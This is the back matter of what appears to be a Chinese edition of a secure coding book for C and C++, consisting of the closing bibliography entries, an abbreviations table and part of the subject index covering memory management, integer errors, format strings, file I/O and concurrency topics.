- [Xie 2004] Xie, N., N. R. Mead, P. Chen, M. Dean, L. Lopez, D. Ojoko-Adams, and H. Osman. SQUARE Project: Cost/Benefit Analysis Framework for Information Security Improvement Projects in Small Companies (CMU/SEI-2004-TN-045, ADA431118). Pittsburgh, PA: Software Engineering Institute, Carnegie Mellon University, 2004. www.sei.cmu.edu/library/abstracts/reports/04tn045.cfm.

- [Yu 2009] Yu, F., T. Bultan, and O. H. Ibarra. “Symbolic String Verification: Combining String Analysis and Size Analysis.” In Proceedings of the 15th International Conference on Tools and Algorithms for the Construction and Analysis of Systems: Held as Part of the Joint European Conferences on Theory and Practice of Software, York, UK, March 22–29, 2009. Lecture Notes in Computer Science. Berlin: Springer-Verlag, 2009.

## 缩略语

| 缩写 | 定义 |
| :--- | :--- |
| ABI | 应用程序二进制接口 |
| ACL | 访问控制列表 |
| AFP | AppleTalk文件协议 |
| AFS | Andrew文件系统 |
| AIR | 仿佛无限范围 |
| ANSI | 美国国家标准学会 |
| API | 应用程序编程接口 |
| APT | 高级持续威胁 |
| ASCII | 美国信息交换标准代码 |
| ASLR | 地址空间布局随机化 |
| ASN | 抽象语法标记 |
| ATM | 自动柜员机 |
| BCPL | 基础组合编程语言 |
| BFF | 基础模糊测试框架（CERT软件测试工具） |
| BP | 基址指针 |
| BSD | 伯克利软件发行版 |
| BSS | 由符号启动的块 |
| CDE | 通用桌面环境 |
| CFS | 加密文件系统 |
| CISC | 复杂指令集计算机 |
| CMOS | 互补金属氧化物半导体 |
| CMU | 卡内基梅隆大学 |
| CPP | C预处理器 |
| CPU | 中央处理器 |
| CR | 回车 |
| CRED | C范围错误检测器 |
| CRT | C运行时 |
| CSI | 计算机安全研究所 |
| CVS | 并发版本系统 |
| DAG | 有向无环图 |
| DARPA | 国防高级研究计划署 |
| DCOM | 分布式组件对象模型 |
| DEP | 数据执行保护 |
| DFS | 分布式文件系统 |
| DHCP | 动态主机配置协议 |
| DHS | 国土安全部 |
| DLL | 动态链接库 |
| DoS | 拒绝服务 |
| DRAM | 动态随机存取存储器 |
| EBP | 扩展基址指针 |
| EGID | 有效组ID |
| EIP | 扩展指令指针 |
| ELF | 可执行和链接格式 |
| EOF | 文件结束 |
| EUID | 有效用户ID |
| EXE | 可执行文件 |
| FD | 前向指针 |
| FedCIRC | 联邦计算机事件响应中心 |
| FOE | 故障观察引擎（CERT软件测试工具） |
| FTP | 文件传输协议 |
| GB | 千兆字节 |
| GC | 垃圾回收器 |
| GCC | GNU C编译器（也称为GNU编译器套件） |
| GDB | GNU调试器 |
| GID | 组ID |
| GMP | GNU多精度（算术库） |
| GNU | GNU不是UNIX！ |
| GOT | 全局偏移表 |
| GSWTK | 通用软件包装器工具包 |
| GUI | 图形用户界面 |
| HFS+ | 分层文件系统扩展格式 |
| HP-UX | 运行在惠普工作站上的UNIX版本 |
| HTML | 超文本标记语言 |
| HTTP | 超文本传输协议 |
| IAT | 导入地址表 |
| IBM | 国际商业机器公司 |
| ID | 识别 |
| IDS | 入侵检测软件 |
| IE | 互联网资源管理器 |
| IEC | 国际电工委员会 |
| IEEE | 电气和电子工程师学会 |
| IIS | 互联网信息服务器 |
| I/O | 输入/输出 |
| IP | 互联网协议 |
| IPC | 进程间通信 |
| IRC | 互联网中继聊天 |
| ISC | 互联网系统联盟 |
| ISO | 国际标准化组织 |
| IT | 信息技术 |
| JDK | Java开发工具包 |
| JFS | 日志文件系统 |
| JIT | 即时 |
| JNI | Java本地接口 |
| JPEG | 联合图像专家组 |
| LF | 换行 |
| LHS | 左侧 |
| LIFO | 后进先出 |
| LSD | 最后谵妄阶段（研究小组） |
| MDAC | Microsoft数据访问组件 |
| MIME | 多用途互联网邮件扩展 |
| MIPS | 每秒百万条指令 |
| MIT | 麻省理工学院 |
| MS | 微软 |
| MTA | 邮件传输代理 |
| NaI | 不是整数 |





- NaN 不是数字
- NCS 国家通信系统
- NFS 网络文件系统
- NIPC 国家基础设施保护中心
- NIST 国家标准与技术研究院
- NTBS 空终止字节字符串
- NTMBS 空终止多字节字符串
- NVD 国家漏洞数据库
- OS 操作系统
- OSF 开放软件基金会
- PC 程序计数器
- PE 可移植可执行文件
- PEB 进程环境块
- PID 进程标识符
- PLT 过程链接表
- RAII 资源获取即初始化
- RAM 随机存取存储器
- RDS 远程数据服务
- RFC 请求意见稿
- RGID 实际组 ID
- RHS 右侧
- ROM 只读存储器
- RPC 远程过程调用
- RTC 运行时检查
- RTL 运行时链接器
- RTTI 运行时类型信息
- RUID 实际用户 ID
- SANS 系统管理、审计、网络、安全研究所
- SATE 静态分析工具展览会
- SCADA 监控控制与数据采集
- SCALe 源代码分析实验室
- SDK 软件开发工具包
- SDL 安全开发生命周期
- SEH 结构化异常处理
- SEI 软件工程研究所
- SIMD 单指令流多数据流
- SMB 服务器消息块
- SMP 对称多处理
- SP 栈指针
- SQL 结构化查询语言
- SQUARE 系统质量需求工程
- SSCC 安全 C/C++
- SSE 流式 SIMD 扩展
- SSGID 保存的设置组 ID
- SSH 安全外壳协议
- SSP 栈粉碎保护器
- SSUID 保存的设置用户 ID
- STL 标准模板库
- SVR4 AT&T/USL UNIX 系统 V 发行版 4
- TCP 传输控制协议
- TEB 线程环境块
- TIS 工具接口标准委员会
- TOATTOU 审计时间到使用时间
- TOCTOU 检查时间，使用时间（另见 TOCTTOU）
- TOCTTOU 检查时间到使用时间
- TORTTOU 替换时间到使用时间
- TR 技术报告
- TSP 团队软件过程
- TSP-Secure 安全软件开发团队软件过程
- UDF 通用磁盘格式
- UDP 用户数据报协议
- UFS UNIX 文件系统
- UID 用户标识符
- UNC 通用命名约定
- URL 统一资源定位符
- USL UNIX 系统实验室
- VEH 矢量异常处理
- VLA 变长数组
- VM 虚拟内存或虚拟机
- VPN 虚拟专用网络
- VPTR 虚拟指针
- VTBL 虚函数表
- XDR 外部数据表示
- XML 可扩展标记语言
- XSI X/Open 系统接口
- XSS 跨站脚本

## 索引

注：页码后跟 f 和 t 分别表示图和表。脚注用 n 表示。

### A

- ABA 问题，393–398
- ABI（应用程序二进制接口），127–128
- 绝对路径名，405–406，432
- 加速需求方法 (ARM)，484
- 访问控制列表 (ACL)，413
- 访问权限，分析与缩减，494–495
- ACL。另见 访问控制列表 (ACL)
- ActiveX 控件，其中的漏洞，515
- 加法运算，260–267
  - 反码，233
- 地址空间布局随机化 (ASLR)，111–116
- Adve, Vikram，506
- AHP（分析层次过程），485
- AIR。另见 仿佛无限范围 (AIR) 整数模型
- 警报 TA06-081A，428
- aligned_alloc() 函数，146，148–149，153
  - 返回值：成功和错误，217，217t
- 对齐
  - 定义，147
  - 扩展，148
  - 基本，148
  - 更强/更严格，148
  - 较弱，148
- alloca() 函数，149–150
- 分配函数，163–168
  - 针对数组类型，163
  - 与释放函数，正确配对，176，176t
  - 失败，164–168，172
  - C 和 C++ 分配与释放函数的不正确配对，172–173
  - 针对非数组类型，163
- Amdahl 定律，361，362f
- 美国国家标准学会 (ANSI)
  - C 标准，20
  - X3J11 委员会，19–20
- 分析层次过程 (AHP)，485
- 《C++ 参考手册注释版》(Ellis 和 Stroustrup)，20
- ANSI。另见 美国国家标准学会 (ANSI)
- Apple 文件系统分支，与等效性错误，436–437
- 应用程序二进制接口 (ABI)，127–129
- 应用程序验证器，222
- 任意内存写入，124–125，127
  - 与 atexit() 函数，133–134
  - 与 .dtors 节，129–131
  - 与全局偏移表，127–129
  - 与 longjmp() 函数，134–136
  - 与结构化异常处理，138–139
  - 与系统默认异常处理，139
  - 与虚拟指针，133
- 任意写入条件，288
- 任意精度算术，227，292–293
- 弧注入，64，69–70
- 软件开发中的架构与设计，486–503
- Arena，jemalloc，216
- 参数，309–310
  - 命令行，43–44
  - 直接访问，335–337
  - 恶意，64
  - 命名，313
  - 传递，313
  - 顺序排列，312–313
  - 可变数量的，309–312
- 参数指针，323
  - 推进，324–325
  - 与缓冲区扩展，346
  - 与可变参数函数实现，344–345
  - 移动，324–325
- Ariane 5 运载火箭，301
- 算术。另见 整数
  - 任意精度解决方案，227，292–293
  - C 语言解决方案，293
  - 大数，227
  - GMP (GNU 多精度算术库)，292
  - Java BigInteger，292
  - 模运算 (modwrap 语义)，302
  - 反码，233
  - 指针，260，304
  - 通常整数转换，249
- 算术运算
  - 加法，260–267
  - 反码，233
  - 除法与取余，274–279
  - 乘法，269–274
  - 减法，267–269
- ARM (加速需求方法)，484
- 数组，30
  - 字符，30
  - 计数，40
  - 定长，以及来自无界源的数据，43
  - 长度，40
  - 标量与，174–175
  - 大小，31–32，40
  - 变长 (VLA)，150–151
- 《计算机程序设计艺术》(Knuth)，181–182
- 仿佛无限范围 (AIR) 整数模型，303–304，505
  - 与观察点，303–304
- 仿佛规则，369
- ASLR (地址空间布局随机化)，111–116
- asprintf() 函数，340

### B

- 基本字符集，32
- 基础组合编程语言 (BCPL)，19
- 基础模糊测试框架 (BFF)，514
- basic_string，36–37
- basic_string 类，80–81
  - 使用时的错误，81–83
- BCPL。另见 基础组合编程语言 (BCPL)
- 最佳匹配内存分配，181
- BFF (基础模糊测试框架)，514
- 黑盒模糊测试，513–514
- 黑名单，501–502
- Blaster 蠕虫，1–5，2f，117
  - 其利用的有缺陷的逻辑，5，5f
- 块设备，407
- Boehm-Demers-Weiser 保守垃圾回收器，169
- 边界，定义，30
- 可利用的边界，500–501，501f
- 边界标记，181，181n，201–202，201f
- 分支
  - 条件，71–72
  - 无条件，71–72，72f
- BSS 段，123–124
- 缓冲区溢出，53–54，53f，70，118–120。另见 字符串
  - 弧注入，64，69–70
  - 代码注入，64–70
  - 检测，72，101–102
  - dllmalloc
    - 前链接技术，191–195
    - 取消链接技术，185–191
  - 格式化输出函数与，319–321
  - 堆中，185–191
    - 前链接技术，191–195
    - 取消链接技术，185–191
  - 边界不足的循环与，122–123
  - 缓解策略，检测与恢复，72，101–102
  - 预防，72，102
  - RtlHeap，202–207
  - 从中安全恢复，72，101–102
  - 栈段中，59
  - 漏洞，117–118
- _builtin_object_size() 函数，102–106
- _builtin___strcpy_chk() 函数，105–106
- Butenhof, David，368

### C

- C*，20
- C 和 C++
  - 替代方案，25
  - 后代，20
  - 历史，19–20
  - 与实现定义行为，22，23
  - 遗留代码，24
  - 与区域设置特定行为，21，23
  - 流行度，17–18，18f，19f
  - 可移植性，23–24
  - 安全问题，21–24
  - 标准，20
  - 与类型安全，24
  - 与未定义行为，22–24
  - 与未指定行为，21–22
  - 与漏洞，21
- C11 附录 K 边界检查接口，73–76，282，340–341
- 《C++ 编码标准：101 条规则、指南和最佳实践》(Sutter 和 Alexandrescu)，83
- 《C 程序设计语言》(Kernighan 和 Ritchie)，19，181–182
- C 范围错误检测器 (CRED)，107–108
- C 运行时 (CRT) 库，在 Win32 中，197–198
- C 标准，内存管理函数，146–147
- calloc() 函数，147，152，153–154，173
  - 与整数回绕漏洞，284
  - 成功和错误时的返回值，217，217f
- 金丝雀
  - 随机 XOR，109
  - 栈，108–109，140
- 规范化，439–442，499–500
- 大小写敏感，与等效性错误，436
- 强制转换，38
- CDE ToolTalk，348–349
- _cdecl，313
- 战略与国际问题研究中心 (CSIS)，重要网络事件列表，10
- Cerb CerbNG，并发漏洞，400
- CERT 公告
  - CA-1996-20，428
  - CA-1996-24，428
  - CA-1996-25，428
  - CA-1997-05，428
  - CA-1997-06，118





- CA-2000-06, 118
- CA-2000-13, 348
- CA-2001-27, 349
- CA-2002-33, 223
- CA-2003-02, 223
- CA-2003-07, 428
- CA-2003-12, 428
- CA-2003-16, 2
- CA-2003-25, 428
- CERT C 安全编码标准 (Seacord), 482–483, 510
  - “数组 (ARR),” 30
  - ARR01-C, 31–32
  - ARR32-C, 150
  - DCL03-C, 273
  - DCL12-C, 292
  - DCL34-C, 366–367
  - ERR00-C, 76
  - ERR02-C, 88
  - ERR03-C, 75
  - ERR33-CPP, 179–180
  - EXP33-C, 151
  - EXP34-C, 155
  - FIO01-C, 429, 432
  - FIO02-C, 440
  - FIO03-C, 432, 455, 456
  - FIO04-C, 45, 53
  - FIO05-C, 450, 464
  - FIO15-C, 429
  - FIO30-C, 338
  - FIO32-C, 445
  - FIO33-C, 45
  - FIO34-C, 86
  - FIO35-C, 86
  - FIO37-C, 64
  - FIO43-C, 460
  - INT01-C, 290
  - INT06-C, 339
  - INT07-C, 240
  - INT13-C, 281
  - INT15-C, 244
  - INT30-C, 293–294, 296
  - INT31-C, 293, 296–297
  - INT32-C, 293, 297
  - INT34-C, 280
  - MEM03-C, 152
  - MEM04-C, 156, 159
  - MEM07-C, 152
  - MEM09-C, 151
  - MEM11-C, 153
  - MEM32-C, 153–154
  - MEM35-C, 156
  - MEM36-C, 149
- MEM08-CPP, 172–173
- MEM39-CPP, 176
- MSC06-C, 153
- MSC10-C, 33
- MSC14-C, 264, 268
- MSC23-C, 162
- MSC34-C, 42
- POS01-C, 467
- POS35-C, 466
- POS36-C, 426
- POS37-C, 428
- SIG30-C, 355
- “信号 (SIG),” 279
- STR00-C, 39
- STR01-C, 73
- STR07-C, 74, 282
- STR30-C, 35
- STR31-C, 39, 41, 76
- STR32-C, 49
- STR35-C, 43
- STR36-C, 36
- CERT 漏洞说明, 11
- VU#29823, 348
- VU#159523, 154
- VU#192038, 222
- VU#210409, 433
- VU#286468, 349
- VU#542081, 223
- VU#568148, 2
- VU#595507, 349
- VU#650937, 223
- VU#866472, 224
- CERT/CC
  - 和编码标准, 482–483
  - 内部威胁中心, 9
  - 安全培训中的作用, 481
  - ROSE Checkers SourceForge, 305
  - 报告给的漏洞, 11, 12, 18
  - 漏洞披露政策, 9n
- 美国商会, 计算机网络, 黑客入侵, 10
- 状态属性更改, 363, 469
- 通道, 分析和缩减, 494–495
- char, 30, 35, 37–39
- 字符设备, 407
- 字符集
  - 基本, 32
  - 执行, 32
  - 多字节, 32. 另请参阅 UTF-8
- 字符串字面量, 34–36
- 字符串, 29–41
- 字符类型, 37–39
  - 整数, 240–241
- 检查清单, 用于软件开发, 516
- 代码注入模式, 463–466
- chroot 监狱, 470, 487n
- chroot() 系统调用, 487, 487n
- clear(), 31
- close() 函数, 410–411, 411t
- cmd.exe, 4
- 代码审计, 515
  - 用于整数范围错误, 306
- 代码注入, 64–69, 70
- CodeSonar, 506
- COFF (通用对象文件格式), 207n
- 通用桌面环境 (CDE), 348
- 通用对象文件格式 (COFF), 207n
- Compass/ROSE 工具, 506–507, 511
- 竞争情报专业人员, 作为威胁, 9–10
- 编译标志, 503–504, 504f
- 编译器, 26–27
  - 安全特性, 503–505
- 编译器检查, 342–343
- 编译器优化, C 中的未定义行为和, 23
- 编译器重排序, 和线程安全, 369–370
- 编译器生成的运行时错误检查, 106, 300–301
- 完全中介, 488–489, 490f
- 完整对象, 148
- 计算机犯罪和安全调查, 2010/2011, 6
- 计算机安全, 12
- 连接字符串, 43–47
- 连接函数, 89–93, 93t
  - 截断, 93–99, 99t
- 并发
  - 和 ABA 问题, 393–398
  - 死锁, 385–391, 462
  - 定义, 353
  - 交错, 355, 356f
  - 活锁, 385
  - 和锁竞争, 383, 392–393
  - 缓解陷阱, 384–398
  - 缓解策略, 368–384
    - 原子操作, 376–378
    - 并发代码属性, 383–384
    - 数据竞争, 370–371
    - 先行发生, 371
    - 不可变数据结构, 383
    - 锁守卫, 375
    - 无锁方法, 379–380
    - 内存屏障 (栅栏), 378–379
    - 内存模型, 368–370
    - 消息队列, 380
    - 互斥锁, 374–375
    - 可重入函数, 383–384
    - 宽松原子操作, 371
  - 信号量, 379
  - 同步原语, 371–374
  - 线程安全, 383–384
  - 并行, 355, 356f
  - 和并行, 355–359
  - 和过早释放锁, 391–392
  - 针对并发编程的常见错误, 362–368
    - 值损坏, 364–365
    - 竞态条件, 362–364
    - 易变对象, 365–368
  - 单线程程序和, 354–355
  - 自旋锁, 398
  - 饥饿, 385
  - 漏洞, 399–401
    - 多核 DRAM 系统中的 DoS 攻击, 399
    - 在系统调用包装器中, 400–401
    - 审计时到使用时 (TOATTOU), 401
    - 检查时到使用时 (TOCTTOU), 401
    - 替换时到使用时 (TORTTOU), 401
- 并发版本系统 (CVS)。参见 CVS
- 并发 C, 20
- 符合标准的程序, 23
- 马特·康弗勒, 198
- const char, 35
- 构造函数属性, 129–131
- 容器虚拟化, 470
- 竞争, 383, 392–393
- 控制流
  - 受信任, 450–451
  - 不受信任, 450–451
- 控制转移指令, 125
- 转换说明, 314–315
- 转换说明符, 315, 315f–316f
- 转换, 整数。参见 整数转换
- 字符串复制函数, 89–92, 92f
  - 截断, 93–99, 99f
- 复制字符串, 43–47
- 成本
  - 冲击波蠕虫, 4
  - 网络犯罪, 6–7, 7f–8f
- 计数递减循环, 290
- 对策。参见 缓解策略
- _countof(数组), 40
- cqual, 343–344
- 破解者。另请参阅 攻击者
  - 定义, 9
- CRED (C 范围错误检测器), 107–108
- 犯罪。参见 网络犯罪分子
- 罪犯。另请参阅 攻击者
  - 作为威胁, 2
- 临界区, 363
- 关键未定义行为, 303–304
- CSIS。参见 战略与国际研究中心 (CSIS)
- .ctors 节, 130
- CVS 缓冲区溢出漏洞, 222
- CVS 服务器双重释放, 214, 223–224
- 网络犯罪
  - 成本, 6–7, 7–8t
  - 传统犯罪转变为, 6, 8t
  - 趋势, 6
  - 报告不足, 6
  - 未被注意, 6
  - 未报告, 6
- 2010 年网络安全观察调查, 6
- 网络恐怖主义, 10
- Cyclone, 25
- Cygwin, 25, 25n

### D

- D 编程语言, 25
- DAG。参见 有向无环图 (DAG)
- 数据
  - 临时, 处理, 498
  - 封装, 497
  - 外部, 受信任 vs. 不受信任, 50
  - 输入验证和, 497–498
  - 位置, 122–123
  - 在非标准格式中, 处理, 498
  - 清理, 500. 另请参阅 黑名单; 白名单
  - 规范, 497
  - 被污染的, 51–52
- 数据执行保护 (DEP), 114–115
- 数据模型, 241, 241t
- 数据并行, 357–359, 357f
- 数据指针, 121, 124–125
- 数据竞争, 370–371. 另请参阅 死锁
- 数据流, 408
- 死锁, 385–391, 462
- 释放函数, 163, 164, 168–169
  - 和分配函数
    - 正确配对, 176, 176t
    - 错误配对, 172–173
  - 针对数组类型, 163
  - 针对非数组类型, 163
  - 抛出异常, 179–180
- decode_pointer() 函数, 140–142
- 缺陷报告 (DR) 400, 161–162
- 纵深防御, 72, 120, 511–512
- 防御策略。参见 缓解策略
- Déjà vul, 152
- Dekker 示例, 369, 378
- delete 表达式, 162, 172–173
- 拒绝服务 (DoS), 4, 4n
- DEP (数据执行保护), 114–115
- 国土安全部, 软件保证课程项目, 481
- 析构函数属性, 129–131
- 检测和恢复策略
  - 缓冲区溢出, 72, 101–102
  - 运行时保护, 111–113
- 开发软件。参见 软件开发
- 开发平台, 25–27
- 设备文件, 407, 445–448
  - 防止对...的操作, 445–448
- 迪纳卡尔·杜尔贾蒂, 506
- 直接访问, 参数, 335–337
- 有向无环图 (DAG), 404
- 目录, 405, 406
  - 安全, 429, 470
  - 共享, 458–461
- 目录遍历, 432–435
  - 易受攻击的产品, 434, 434t
- 除法操作, 274–279
- dlmalloc, 182–191
  - 已分配和空闲内存块, 结构, 182–183, 183f
  - 缓冲区溢出
    - 前链技术, 191–195
    - 取消链接技术, 185–191
  - 双重释放漏洞, 191–195
  - 空闲列表双链结构, 183–184, 183f
  - unlink() 宏, 184, 185f
  - 写入已释放内存, 195–196
- DoS。参见 拒绝服务 (DoS)
- 双重释放漏洞, 157, 158, 160, 177–178. 另请参阅 CVS 服务器双重释放
  - dlmalloc, 191–195
  - RtlHeap, 208–211
- DRAM。参见 动态随机存取存储器 (DRAM) 系统
- Dranzer 工具, 515, 515n
- .dtors 节, 129–131
- 动态分析, 在竞态条件检测中, 471
- 动态内存分配器, 146
- 动态内存管理, 145–224
  - aligned_alloc() 函数, 146, 148–149, 153
  - 对齐, 147–149
  - alloc() 函数, 149–150
  - 分配函数, 146–147
  - 最佳匹配分配, 181
  - C++, 162–172
    - 常见错误, 172–180
    - 分配失败处理, 172
  - calloc() 函数, 147, 152–154
  - 常见错误, 151–162, 172–180
    - 检查返回值, 153–155
    - 解引用空指针或无效指针, 155–156
  - DR #400, 161–162
  - 多次释放内存, 157–158
  - 配对不当的函数, 172–176




- 初始化，151–153
- 内存泄漏，158
- 引用已释放的内存，156–157
- 标量和数组，174–175
- 零长度分配，159–160
- 一致的约定，用于，212–213
- 首次适配分配，181
- free() 函数，147
- 内存管理函数配对不当及，172–176
- C 和 C++ 分配与释放函数配对不当及，172–173
- 标量和数组运算符配对不当及，174–175
- malloc 函数，146–147
- 缓解策略，212–222
- 显著漏洞，222–224
- 与随机化，215
- realloc() 函数，146, 149, 153
- 动态随机存取存储器（DRAM）系统，多核，其中的 DoS 攻击，399
- 动态随机输入功能测试，513–514
- 动态存储分配，181–182
- 动态存储持续时间，162
- 静态内容的动态使用，338–339

## E

- ECLAIR，506, 506n
- 机制经济性，488–489
- 电子犯罪。参见 网络犯罪
- Edison Design Group (EDG) 编译器，507
- Education
  - 在线安全编码课程，481
  - 在安全编码中，480–481
- 《Effective C++》（Meyers），341
- 有效组 ID (EGID)，416–427
- 有效用户 ID (EUID)，415–427
- Eiffel，20
- eip 寄存器。参见 指令指针 (eip)
- ELF（可执行和可链接格式），127–129
- encode_pointer() 函数，140–142
- 环境，受监督的，496
- 等效性错误，435–437
- 错误条件
  - 并发编程，362–368
  - 值损坏，364–365
  - 竞态条件，362–364
  - 易失对象，365–368
  - 动态内存管理，151–162, 172–180
    - 检查返回值，153–155
    - 解引用空指针或无效指针，155–156
    - DR #400，161–162
    - 多次释放内存，157–158
    - 函数配对不当，172–176
    - 初始化，151–153
    - 内存泄漏，158
    - 引用已释放的内存，156–157
    - 标量和数组，174–175
    - 零长度分配，159–160
  - 整数，242t, 255t–256t。另参见 整数溢出
    - 转换错误，285, 288
    - 异常条件错误，256–257, 257t
    - 整数类型范围错误，288
    - 非异常整数逻辑错误，287–288
    - 符号错误，251, 254
    - 截断错误，251, 254, 256–257, 257t, 259–260, 285–287, 288
  - 字符串操作，42–50
    - 空终止错误，48–49
    - off-by-one 错误，47
    - 字符串截断，49
    - 无界字符串复制，42–47
    - 不使用函数，49–50
- 转义序列，34
- EServer 受密码保护的文件访问漏洞，436
- Ettercap 版本 NG-0.7.2，349
- Evans, Jason，216。另参见 jemalloc 内存管理器
- 事件线程，380
- 异常，定义，136
- 异常处理，136–139, 206
  - 对于 new 运算符，165
  - 结构化的，136–139
  - 系统默认，136–137, 139
  - 矢量的，136–137
- Exec Shield，346
- 可执行和可链接格式 (ELF)，127–129
- 执行禁用 (XD) 位，114
- 执行禁止 (XN) 位，114
- 执行字符集，32
- “利用系统调用包装器中的并发漏洞”（Watson 著），400
- 漏洞利用，16–17
  - arc 注入，69–70
  - 代码注入，64–69, 70
  - 定义，16
  - 针对 `lsPasswordOK` 程序的栈粉碎攻击，59–64
  - 概念验证，16
  - 远程过程调用，Blaster 蠕虫和，3–4
  - 面向返回的编程，71–72
- 扩展对齐，148
- 扩展基址指针 (ebp) 寄存器，56–57
- 扩展字符，32
- 扩展整数，226, 241
- 提取运算符，46–47

## F

- 安全默认值，488–489
- 故障观测引擎 (FOE)，514, 514n
- Fallon, Elias，512
- 假阴性，在静态分析中，507–509, 508t
- 假阳性，304
  - 在静态分析中，507–509, 508t
- _快速调用_，313
- fchmod() 函数，430–431
- fclose() 函数，410
- fcntl() 函数，64, 84–86, 87, 89t
- 文件
  - 属性，448–450
  - 关闭，217
  - 创建而不替换，453–456
  - 标识，432–450
    - 使用多个文件属性，448–450
  - 打开和关闭，409–410
  - 安全删除，444
  - 特殊文件，406–407, 445
  - 流，408
  - 临时文件
    - 和适当权限，460, 461t
    - 创建而不替换，460, 461t
    - 创建函数，459–460, 461t
    - 在共享目录中创建，459–460, 461t
    - 和独占访问，460, 461t
    - 在终止前删除，460, 461t
    - 使用唯一且不可预测的文件名，459–460, 461t
- 文件 I/O
  - 访问控制，413–432
    - 更改权限，417–421
      - 权限管理函数，419–421
    - 进程权限，415–417
    - UNIX 文件权限，413–415
  - 基础知识，403–407
    - 字节输入/输出函数，407
    - 在 C++ 中，412
  - 并发，467–469
    - 建议锁，458
    - 独占锁，458
    - 文件锁定，456–458
    - 强制锁，458
    - 命名互斥对象，457–458
    - 命名信号量，457–458
    - 共享锁，458
    - 同步原语，456–458
    - 跨进程同步，456–458
    - 受信任/不受信任的控制流，450–451
  - 数据流，408
  - 和独占访问，456–458
  - 接口，407–412
  - 缓解策略，461–471
    - 原子操作，463
    - 检查符号链接，464–467
    - chroot 监狱，470
    - 关闭竞争窗口，462–467
    - 容器虚拟化，470
    - 控制对竞争对象的访问，469–471
    - 动态分析工具，471
    - 消除竞争对象，467–469
    - 暴露控制，470–471
    - 文件描述符与文件名，468–469
    - Helgrind 工具，471
    - 互斥迁移，462
    - 最小权限原则，469
    - 竞争检测工具，471
    - 重新打开文件，463–464
    - 安全目录，470
    - 共享资源，467–468
    - 静态分析工具，471
    - Thread Checker，471
    - 线程安全函数，462–463
    - 和跨进程同步，456–458
  - 漏洞
    - 目录遍历，432–435
    - 路径等效性，435–437
    - 权限提升，418
    - 符号链接相关，438–439
    - 检查时间与使用时间 (TOCTOU)，451–453, 455
  - 宽字符输入/输出函数，408, 412
- 文件锁，458
  - 建议锁，458
  - 独占锁，458
  - 强制锁，458
  - 共享锁，458
- 文件名，405–406
  - 绑定到文件对象，432
  - 规范化，439–442
  - 唯一且不可预测，用于临时文件，459–460, 461f
  - 使用文件描述符代替，468–469
- 文件系统，404–406
  - 分布式，404
  - 层次结构，404
- 财务损失。参见 成本
- 有限状态自动机 (FSA)，420, 420f
- 首次适配内存分配，181
- 标志，316
  - 编译，503–504, 504f
- 浮点数，299–300, 324
- fmemopen() 函数，78–79
- FOE (故障观测引擎)，514, 514n
- foo() 函数，57
  - 函数尾序，58–59
  - 函数头序，58, 58f
- Foote, Jonathan，514
- fopen() 函数，409–410, 411f
  - 和文件创建，453–456
  - 和权限，429–432
- fopen_s() 函数，456
- 格式化字符串，309–310, 314–318
  - 中的转换说明，314–315
  - 转换说明符，315, 315f–316t
  - 动态的，338–339
  - 从中排除用户输入，338
  - 标志，316
  - 解释，314
  - 长度修饰符，317, 317f–318t
  - 中的普通字符，314
  - 精度，316
  - 宽度，316
- 格式化字符串漏洞，319–320, 349–351
  - 暴力破解，351
  - 和使程序崩溃，321–322
  - 和击败栈随机化，332–333
  - 检测，静态污点分析和，343–344
  - 和直接参数访问内存写入，335–337
  - 可利用的，321, 349–351
  - 基于堆的，利用，351
  - 和查看内存内容，324–326, 325f
  - 和查看栈内容，322–324, 323f
  - 宽字符的，332
  - 和以两个字写入地址，334–335
  - WU-FTP，319
- FormatGuard，346–347
- 格式化输出，309–351
  - 缓解策略，337–348
    - C11 附录 K 边界检查接口，340–341
    - 编译器检查，342–343
    - 静态内容的动态使用，338–339
    - 从格式化字符串中排除用户输入，338
    - Exec Shield，346
    - FormatGuard，346–347
    - iostream 与 stdio，341–342
    - 修改可变参数函数实现，344–346
    - 限制写入的字节数，339–340
    - 静态二进制分析，347–348
    - 静态污点分析，343–344
    - 测试，342
    - -Wformat 标志，343
    - -Wformat-nonliteral 标志，343
    - -Wformat-security 标志，343
  - 可变参数函数，309–313, 344–346
  - 漏洞
    - 缓冲区溢出，319–321
    - CDE ToolTalk，348–349
    - 使程序崩溃，321–322
    - 直接参数访问，335–337
    - Ettercap 版本 NG-0.7.2，349
    - 国际化，331
    - 输出流，321




- 覆盖内存, 326–331
- 查看内存内容, 324–326, 325f
- 查看栈内容, 322–324, 323f
- 华盛顿大学 FTP 守护进程, 348
- 宽字符, 322
- 用两个字写地址, 334–335
- 格式化输出函数, 313–319
  - 与缓冲区溢出, 319–321
  - 利用, 319–332
  - GCC 实现, 318
  - 限制, 318
  - Visual C++ 实现, 318–319
  - 长度修饰符, 319
  - 限制, 319
  - 精度, 319, 319t
- 贾斯汀·福雷斯特, 514
- 福蒂凯, 506
- fprintf(), 314
- 帧, 定义, 56
- 空闲链表, 198–200, 200f
- FreeBSD, 214–215, 216
- free() 函数, 152, 156–157, 162, 173, 181, 181n
- fstat() 函数, 449–450
- FTP 会话, 目录遍历漏洞, 433–434
- 函数。另请参阅特定函数
- 函数尾序, 58–59
- 函数指针, 121, 123–124
  - 解码, 140–142
  - 解码, 140–142
  - 编码, 140–142
  - 加密, 140–142
- 函数头序, 58
- 模糊测试, 513–515
- fwrite() 函数, 39

## G

- 小工具
  - 定义, 71
  - 面向返回编程的小工具集, 71–72, 71f
  - 图灵完备的小工具集, 71
- 垃圾回收, 169–172, 212
- GCC (GNU 编译器套件), 26–27, 506
  - 对象大小检查, 102–106
  - 安全诊断, 507
- 《骨上无辜之肉的几何》（Shacham）, 72
- getchar() 函数, 84–86
- getdelim() 函数, 88
- getFiletype() 函数, 448
- getline() 函数, 77, 87–89, 89t
- gets() 函数, 42–43, 46, 51–53, 64, 84
  - 替代方案, 84–89, 89t
- gets_s() 函数, 86–87, 89t

## H

- 全局偏移表 (GOT), 128–129
- 沃尔夫拉姆·格洛尔, 182
- GLSA 200506–07, 349
- GMP (GNU 多精度算术库), 292
- GNU 编译器套件 (GCC), 26–27, 506
  - 对象大小检查, 102–106
- GNU libc 分配器, 182
- GNU 多精度算术库 (GMP), 292
- GOT (全局偏移表), 128–129
- 组 ID (GID), 413
- /etc 标志, 503–504, 504f
- GSWKT (通用软件包装器工具包), 并发漏洞, 400
- 保护页, OpenBSD, 216
- 《软件工程知识体系指南》（Bourque and Dupuis）, 483–484
- 指南, 用于软件开发, 516

- 黑客
  - 出于政治动机的攻击, 10
  - 作为威胁, 8–9
- 《黑客的乐趣》（Warren）, 299
- 先行发生, 371
- 硬链接, 442–445, 443f
  - 与软链接相比, 444, 444f
- 危险指针, 395–396
